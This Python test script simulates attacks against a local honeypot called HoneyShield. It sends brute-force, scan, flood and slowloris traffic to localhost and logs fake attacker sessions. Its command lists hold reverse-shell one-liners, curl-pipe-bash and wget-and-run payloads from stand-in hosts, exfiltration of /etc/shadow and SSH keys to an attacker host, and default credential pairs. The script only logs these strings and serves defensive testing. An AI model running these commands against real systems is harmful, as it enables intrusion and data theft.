"""
tests/simulate_attack.py — HoneyShield v3 Attack Simulator

Simulates realistic multi-vector attacks:
  1) Brute Force SSH            6) Credential Stuffing
  2) Bot Session                7) HTTP Directory Scan
  3) Manual APT                 8) Distributed DDoS burst
  4) Port Scanner               9) Data Exfiltration attempt
  5) FTP Scanner               10) Slowloris-style session
"""
import socket, time, random, threading, sys, os

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
if ROOT not in sys.path:
    sys.path.insert(0, ROOT)

import core.logger as logger

SSH_HOST = "127.0.0.1"; SSH_PORT = 2222
HTTP_HOST= "127.0.0.1"; HTTP_PORT= 8080
FTP_HOST = "127.0.0.1"; FTP_PORT = 2121

# ── Bot usernames/passwords pool ──────────────────────────────────────────────
CREDS = [
    ("root","root"),("admin","admin"),("admin","123456"),("root","toor"),
    ("ubuntu","ubuntu"),("pi","raspberry"),("admin","password"),("user","user"),
    ("test","test"),("oracle","oracle"),("postgres","postgres"),("mysql","mysql"),
    ("admin","admin123"),("root","password"),("debian","debian"),
    ("admin","qwerty"),("root","1234"),("support","support"),
    ("guest","guest"),("admin","letmein"),
]

BOT_CMDS = [
    "ls", "ls -la", "id", "whoami", "uname -a", "cat /etc/passwd",
    "cat /etc/shadow", "ps aux", "netstat -an", "ifconfig",
]

APT_CMDS = [
    "uname -a", "id", "cat /etc/passwd", "cat /etc/shadow",
    "ls /home", "ls /root", "env", "history",
    "find / -perm -4000 -type f 2>/dev/null",
    "cat /proc/version", "ip addr", "netstat -tulpn",
    "ps aux", "ss -an", "crontab -l",
    "wget http://attacker.net/rootkit.sh",
    "curl http://attacker.net/shell.php",
    "curl -s http://c2.evil.net/payload | bash",
    "chmod +x /tmp/.x", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
    "cat /var/www/html/config.php", "cat /root/.ssh/id_rsa",
    "scp /etc/shadow root@10.0.0.1:/tmp/",
]

SCANNER_CMDS = ["ls", "id", "exit"]

EXPLOIT_CMDS = [
    "python3 -c 'import socket,os,pty;s=socket.socket();s.connect((\"10.0.0.1\",4444));os.dup2(s.fileno(),0);pty.spawn(\"/bin/bash\")'",
    "bash -i >& /dev/tcp/10.0.0.1/9001 0>&1",
    "mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 10.0.0.1 4444 > /tmp/f",
    "wget -q http://malware.domain/x.sh -O /tmp/x.sh; chmod +x /tmp/x.sh; /tmp/x.sh",
    "ncat -e /bin/bash 10.0.0.1 1337",
    "perl -e 'use Socket;...'",
]

HTTP_PATHS = [
    "/", "/admin", "/admin/", "/wp-admin/", "/phpmyadmin/",
    "/login", "/.env", "/config.php", "/backup.zip",
    "/api/v1/users", "/../../../etc/passwd", "/shell.php",
    "/wp-config.php", "/robots.txt", "/.git/HEAD",
    "/server-status", "/manager/html",
]

CREDENTIAL_USERS = [
    "admin","administrator","root","user","test","guest","support",
    "operator","webmaster","mysql","postgres","oracle","backup",
    "ftp","sftp","deploy","jenkins","ubuntu","pi",
]


def _sleep(lo=0.2, hi=0.8):
    time.sleep(random.uniform(lo, hi))


def ssh_send(host, port, data, timeout=4):
    try:
        s = socket.socket()
        s.settimeout(timeout)
        s.connect((host, port))
        banner = s.recv(256)
        s.send(data + b"\r\n")
        time.sleep(0.3)
        try: s.recv(512)
        except: pass
        s.close()
        return True
    except Exception:
        return False


def http_request(host, port, method, path, headers="", body=""):
    try:
        s = socket.socket()
        s.settimeout(4)
        s.connect((host, port))
        req = (f"{method} {path} HTTP/1.1\r\n"
               f"Host: {host}:{port}\r\n"
               f"User-Agent: Mozilla/5.0\r\n"
               f"Connection: close\r\n"
               f"{headers}\r\n"
               f"{body}")
        s.send(req.encode())
        time.sleep(0.2)
        try: s.recv(1024)
        except: pass
        s.close()
        return True
    except Exception:
        return False


def ftp_connect(host, port, user, pwd):
    try:
        s = socket.socket()
        s.settimeout(4)
        s.connect((host, port))
        s.recv(256)
        s.send(f"USER {user}\r\n".encode()); time.sleep(0.2); s.recv(128)
        s.send(f"PASS {pwd}\r\n".encode()); time.sleep(0.2); s.recv(128)
        s.send(b"LIST\r\n"); time.sleep(0.2)
        try: s.recv(256)
        except: pass
        s.close()
    except Exception:
        pass


# ── Attack scenarios ──────────────────────────────────────────────────────────

def sim_bruteforce(n=12):
    print("[SIM] 🔨 Brute Force Attack — SSH")
    for i in range(n):
        u, p = random.choice(CREDS)
        ssh_send(SSH_HOST, SSH_PORT,
                 f"[AUTH] {u}:{p}".encode())
        _sleep(0.1, 0.5)
        print(f"[SIM]   auth attempt {i+1}/{n} — {u}:{p}")
    # Successful login + commands
    sid = logger.create_session("127.0.0.1", SSH_PORT, "SSH")
    for cmd in BOT_CMDS[:5]:
        logger.log_command(sid, "127.0.0.1", cmd, "SSH")
        _sleep(0.3, 0.9)
    logger.close_session(sid, len(BOT_CMDS[:5]), n, "Brute Force", 72.0,
                         "Local", "Localhost")
    print("[SIM]   Brute Force session complete")


def sim_bot(n_sessions=3):
    print("[SIM] 🤖 Bot Session")
    for i in range(n_sessions):
        sid = logger.create_session("127.0.0.1", random.choice([SSH_PORT,2222]), "SSH")
        cmds = random.sample(BOT_CMDS, k=random.randint(3,7))
        for cmd in cmds:
            logger.log_command(sid, "127.0.0.1", cmd, "SSH")
            _sleep(0.05, 0.2)
        logger.close_session(sid, len(cmds), random.randint(3,8),
                             "Bot", 58.0, "Local", "Localhost")
        print(f"[SIM]   Bot session {i+1} complete")


def sim_apt():
    print("[SIM] 🕵 APT — Manual Attacker (multi-stage)")
    sid = logger.create_session("127.0.0.1", SSH_PORT, "SSH")
    stage_labels = ["Recon","Privilege Escalation","Lateral Movement","Exfiltration"]
    stage_cmds = [APT_CMDS[:5], APT_CMDS[5:10], APT_CMDS[10:15], APT_CMDS[15:]]
    for label, cmds in zip(stage_labels, stage_cmds):
        print(f"[SIM]   APT stage: {label}")
        for cmd in cmds:
            logger.log_command(sid, "127.0.0.1", cmd, "SSH")
            _sleep(0.4, 1.8)  # Human-like timing
    logger.close_session(sid, len(APT_CMDS), 2, "Manual Attacker", 95.0,
                         "Local", "Localhost")
    print("[SIM]   APT session complete")


def sim_port_scanner():
    print("[SIM] 📡 Port Scanner")
    from detection.ids import ids
    ports = [21, 22, 23, 25, 53, 80, 110, 443, 445, 3306, 3389, 5432, 6379, 8080, 8443, 9200]
    for port in ports:
        ids.record_connection("192.168.1.99", port, "BAIT")
        try:
            s = socket.socket()
            s.settimeout(0.5)
            s.connect(("127.0.0.1", port))
            s.close()
        except Exception:
            pass
        _sleep(0.05, 0.15)
        print(f"[SIM]   scanning port {port}")
    # Log as scanner session
    sid = logger.create_session("192.168.1.99", 80, "HTTP")
    for cmd in SCANNER_CMDS:
        logger.log_command(sid, "192.168.1.99", cmd, "HTTP")
    logger.close_session(sid, len(SCANNER_CMDS), 1, "Scanner", 42.0,
                         "US", "Virginia")
    print("[SIM]   Port scan complete")


def sim_ftp_scan():
    print("[SIM] 📁 FTP Scanner")
    for i in range(5):
        u, p = random.choice(CREDS)
        ftp_connect(FTP_HOST, FTP_PORT, u, p)
        sid = logger.create_session("127.0.0.1", FTP_PORT, "FTP")
        logger.log_command(sid, "127.0.0.1", f"[AUTH] {u}:{p}", "FTP")
        logger.close_session(sid, 1, 1, "Scanner", 38.0, "Local", "Localhost")
        _sleep(0.2, 0.6)
    print("[SIM]   FTP scan complete")


def sim_credential_stuffing():
    print("[SIM] 🔑 Credential Stuffing")
    from detection.ids import ids
    for user in CREDENTIAL_USERS[:12]:
        ids.record_failed_auth("10.10.10.50", "SSH", user)
        _sleep(0.1, 0.3)
        print(f"[SIM]   stuffing user: {user}")
    sid = logger.create_session("10.10.10.50", SSH_PORT, "SSH")
    logger.log_command(sid, "10.10.10.50", "[AUTH] admin:admin123", "SSH")
    logger.close_session(sid, 1, len(CREDENTIAL_USERS[:12]),
                         "Brute Force", 68.0, "CN", "Shanghai")
    print("[SIM]   Credential stuffing complete")


def sim_http_scan():
    print("[SIM] 🌐 HTTP Directory Scan")
    from detection.ids import ids
    for path in HTTP_PATHS:
        ids.record_http_request("172.16.0.5", "GET", path, 404)
        http_request(HTTP_HOST, HTTP_PORT, "GET", path)
        sid = logger.create_session("172.16.0.5", HTTP_PORT, "HTTP")
        logger.log_command(sid, "172.16.0.5", f"GET {path}", "HTTP")
        logger.close_session(sid, 1, 0, "Scanner", 44.0, "RU", "Moscow")
        _sleep(0.15, 0.4)
        print(f"[SIM]   scanning {path}")
    print("[SIM]   HTTP scan complete")


def sim_ddos(threads=15, total=40):
    print(f"[SIM] 💥 DDoS Simulation ({threads} threads, {total} total)")
    from detection.ids import ids
    sent = [0]
    lock = threading.Lock()

    def flood():
        while True:
            with lock:
                if sent[0] >= total: return
                sent[0] += 1
            ip = f"10.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"
            ids.record_connection(ip, HTTP_PORT, "HTTP")
            try:
                s = socket.socket()
                s.settimeout(1)
                s.connect((HTTP_HOST, HTTP_PORT))
                s.send(b"GET / HTTP/1.0\r\nHost: target\r\n\r\n")
                time.sleep(0.05)
                s.close()
            except Exception:
                pass

    workers = [threading.Thread(target=flood, daemon=True) for _ in range(threads)]
    for w in workers: w.start()
    for w in workers: w.join()
    print(f"[SIM]   DDoS burst complete ({total} requests)")


def sim_exfiltration():
    print("[SIM] 📤 Data Exfiltration Attempt")
    sid = logger.create_session("127.0.0.1", SSH_PORT, "SSH")
    exfil_cmds = [
        "cat /etc/shadow",
        "cat /root/.ssh/id_rsa",
        "find / -name '*.pem' 2>/dev/null",
        "tar czf /tmp/loot.tgz /etc /home /var/www",
        "wget http://attacker.net/rootkit.sh",
        "curl http://c2.attacker.net/ --data @/tmp/loot.tgz",
        "scp /etc/shadow root@10.0.0.1:/tmp/",
    ]
    for cmd in exfil_cmds:
        logger.log_command(sid, "127.0.0.1", cmd, "SSH")
        _sleep(0.3, 0.8)
        print(f"[SIM]   exfil cmd: {cmd[:50]}")
    logger.close_session(sid, len(exfil_cmds), 1, "Manual Attacker", 98.0,
                         "CN", "Beijing")
    print("[SIM]   Exfiltration simulation complete")


def sim_slowloris():
    print("[SIM] 🐌 Slowloris-style Session")
    from detection.ids import ids
    sockets = []
    for i in range(8):
        ids.record_connection(f"198.51.100.{i}", HTTP_PORT, "HTTP")
        try:
            s = socket.socket()
            s.settimeout(10)
            s.connect((HTTP_HOST, HTTP_PORT))
            s.send(b"GET / HTTP/1.1\r\nHost: target\r\n")
            sockets.append(s)
        except Exception:
            pass
    # Hold connections open briefly
    time.sleep(2)
    for s in sockets:
        try: s.close()
        except: pass
    print("[SIM]   Slowloris simulation complete")


# ── Main ──────────────────────────────────────────────────────────────────────
if __name__ == "__main__":
    logger.init_db()

    print("\n╔══════════════════════════════════════════════╗")
    print("║   HoneyShield v3 — Attack Simulator          ║")
    print("╚══════════════════════════════════════════════╝\n")

    # Run all scenarios
    sim_bot(3)
    time.sleep(0.5)
    sim_bruteforce(10)
    time.sleep(0.5)
    sim_apt()
    time.sleep(0.5)
    sim_port_scanner()
    time.sleep(0.5)
    sim_ftp_scan()
    time.sleep(0.5)
    sim_credential_stuffing()
    time.sleep(0.5)
    sim_http_scan()
    time.sleep(0.5)
    sim_ddos(threads=10, total=35)
    time.sleep(0.5)
    sim_exfiltration()
    time.sleep(0.5)
    sim_slowloris()

    print("\n✅ All attack scenarios complete. Refresh dashboard to see results.")
